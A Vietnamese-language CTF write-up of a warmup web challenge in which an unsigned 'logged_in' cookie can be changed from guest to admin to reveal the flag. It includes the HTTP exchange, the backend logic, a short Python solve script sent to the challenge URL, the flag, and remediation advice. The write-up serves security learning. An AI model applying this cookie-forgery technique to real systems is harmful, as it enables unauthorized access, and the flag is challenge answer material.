---
title: "[DEMO] Absurd Admin"
ctf_event: "CSS_CTF_2026"
category: "web"
difficulty: "Warmup / Easy"
points: 0
date: "2026-09-28"
operator: "r00tK1ngX"
flag: "FirstFlag{ch0c0lat3CH1PCookie5}"
tags: [web, cookie-manipulation, broken-authentication, sveltekit]
---

# 🚩 [WRITEUP] [DEMO] Absurd Admin (WEB)

## 01. TỔNG QUAN TÁC CHIẾN (EXECUTIVE SUMMARY)
> **Tóm tắt ngắn gọn**: Ứng dụng web xây dựng bằng SvelteKit trên nền tảng Netlify sử dụng cơ chế xác thực phiên người dùng sơ khai: lưu trữ định danh người dùng trực tiếp dưới dạng Cookie bản rõ (`logged_in=guest`), không có chữ ký số (HMAC/JWT) hay kiểm tra session token trên cơ sở dữ liệu. Kẻ tấn công chỉ cần sửa đổi giá trị cookie thành `logged_in=admin` là có thể leo quyền quản trị viên và chiếm đoạt Flag.
- **Mục tiêu**: Vượt qua xác thực để truy cập giao diện dành riêng cho tài khoản quản trị `admin`.
- **Lỗ hổng chính**: Broken Authentication / Insecure Cookie Manipulation (CWE-287 / CWE-565).

---

## 02. TRINH SÁT & MỔ XẺ MÃ NGUỒN (RECON & ROOT CAUSE ANALYSIS)
### A. Triage Ban Đầu (HTTP Probing & Endpoint Analysis)
- **Target URL:** `https://first-flag-absurd-admin.netlify.app/`
- Kiểm tra trang `/login`, ứng dụng cung cấp sẵn tài khoản mặc định: `guest / guest67`.
- Sau khi gửi POST request tới `/api/login` với thông tin đăng nhập `guest`:
```http
POST /api/login HTTP/1.1
Host: first-flag-absurd-admin.netlify.app
Content-Type: application/json

{"username":"guest","password":"guest67"}

HTTP/1.1 200 OK
Set-Cookie: logged_in=guest; Path=/; HttpOnly; SameSite=Lax
Content-Type: application/json

{"success":true}
```

### B. Mổ Xẻ Điểm Gãy Mã Nguồn & Logic
- Phân tích bundle JavaScript phía client (`_app/immutable/nodes/2.DIZDSV1e.js`), ta thấy cấu trúc hiển thị trang chủ `/`:
```javascript
// Nếu _.data.flag có dữ liệu -> hiển thị:
Flag: <code>{_.data.flag}</code>
// Nếu không -> hiển thị:
{_.data.username} does not have access to the flag
```
- Dữ liệu `_.data` được server SSR trả về dựa trên hàm xử lý backend:
```javascript
// Pseudocode backend logic:
const loggedInUser = cookies.get('logged_in');
if (loggedInUser === 'admin') {
    return { signedIn: true, username: 'admin', flag: 'FirstFlag{ch0c0lat3CH1PCookie5}' };
} else if (loggedInUser) {
    return { signedIn: true, username: loggedInUser, flag: null };
}
```
- **Cơ chế lỗi:** Backend tin tưởng tuyệt đối vào giá trị cookie do client gửi lên mà không xác thực tính toàn vẹn (Integrity) hay tính xác thực (Authenticity) thông qua session store hay cryptographic signature.

---

## 03. TƯ DUY NGƯỜI RA ĐỀ (CHALLENGE AUTHOR MINDSET & INTENT)
> *Phần cốt lõi để nâng cấp tư duy: Hiểu người ra đề nghĩ gì khi thiết kế bài toán này.*

- 🎯 **Ý đồ cốt lõi của tác giả (Intended Vulnerability)**:
  - Đây là bài Warmup / Demo đầu tiên của mùa giải CSS CTF 2026: Return of Nexus ("AI generated this website for us. It's super duper secure!").
  - Tác giả châm biếm các ứng dụng do AI tự sinh mã nhưng bỏ quên hoàn toàn các nguyên tắc cơ bản nhất của bảo mật web: State Management & Session Integrity.
  - Tác giả muốn kiểm tra khả năng bắt gói tin HTTP, quan sát `Set-Cookie` header và tư duy can thiệp tham số client-side.

- 🕳️ **Bẫy tâm lý & Rabbit Holes**:
  - Mã nguồn sử dụng framework hiện đại SvelteKit với các chunk tĩnh đóng gói phức tạp, dễ khiến người chơi mới sa đà vào việc deobfuscate các file JS client-side thay vì tập trung vào tương tác HTTP request căn bản.

- ⚡ **Intended Solve vs Unintended Solve**:
  - Khai thác hoàn toàn đúng theo Intended Path: Sửa cookie `logged_in=guest` thành `logged_in=admin`.

---

## 04. QUY TRÌNH KHAI THÁC CHI TIẾT (STEP-BY-STEP EXPLOITATION)
1. **Bước 1**: Đăng nhập bằng tài khoản `guest / guest67` và quan sát cookie được phản hồi trong `Set-Cookie`.
2. **Bước 2**: Nhận thấy cookie chỉ đơn thuần là `logged_in=guest` không hề có hash, timestamp, hay chữ ký.
3. **Bước 3**: Gửi request GET tới trang chủ với header `Cookie: logged_in=admin`.

### 💻 PoC / Exploit Script Hoàn Chỉnh (`solve.py`)
```python
#!/usr/bin/env python3
import requests
import re

TARGET_URL = "https://first-flag-absurd-admin.netlify.app/"

def exploit():
    cookies = {"logged_in": "admin"}
    response = requests.get(TARGET_URL, cookies=cookies)
    
    flag_match = re.search(r"FirstFlag\{[^}]+\}", response.text)
    if flag_match:
        flag = flag_match.group(0)
        print(f"[+] Flag captured successfully: {flag}")
        return flag

if __name__ == "__main__":
    exploit()
```

---

## 05. CHIẾN LỢI PHẨM & CỜ ĐÃ CHIẾM ĐOẠT (FLAG CAPTURE)
```text
FirstFlag{ch0c0lat3CH1PCookie5}
```

---

## 06. KIẾN THỨC VÀ BÀI HỌC RÚT RA (KEY TAKEAWAYS & LESSONS LEARNED)
- 🧠 **Kỹ thuật học được**: Luôn kiểm tra cấu trúc cookie phiên ngay sau khi đăng nhập thành công. Không bao giờ tin tưởng client input đối với vai trò người dùng (Roles / Permissions).
- 🛠️ **Công cụ sử dụng**: `curl`, `python-requests`, Chrome DevTools (Application -> Storage -> Cookies).
- ⚠️ **Kinh nghiệm**: Với các bài Web Warmup, hãy thử nghiệm các vector đơn giản nhất (Cookie editing, Parameter tampering) trước khi chuyển sang các kỹ thuật phức tạp hơn.

---

## 07. GÓC NHÌN PHÒNG THỦ (REMEDIATION & SECURE DESIGN)
- 🛡️ **Cách vá lỗi triệt để**:
  1. Sử dụng **Server-Side Session**: Client chỉ lưu `Session ID` (chuỗi ký tự ngẫu nhiên entropy cao, ví dụ UUIDv4). Toàn bộ thông tin `username`, `role` được lưu trữ an toàn trong Database hoặc Redis ở phía server.
  2. Nếu bắt buộc dùng Stateless Cookie (Client-side Session), phải ký số bằng thuật toán mã hóa mạnh (HMAC-SHA256) với Secret Key bảo mật tuyệt đối ở backend (ví dụ: Signed Cookies hoặc JWT với cơ chế kiểm tra `alg` nghiêm ngặt).
- 🔒 **Thuộc tính Cookie bảo vệ**:
  - `HttpOnly`: Ngăn chặn Javascript độc hại đánh cắp cookie qua lỗ hổng XSS.
  - `Secure`: Bắt buộc cookie chỉ được truyền tải qua giao thức HTTPS đã mã hóa.
  - `SameSite=Strict` hoặc `Lax`: Ngăn chặn tấn công CSRF.
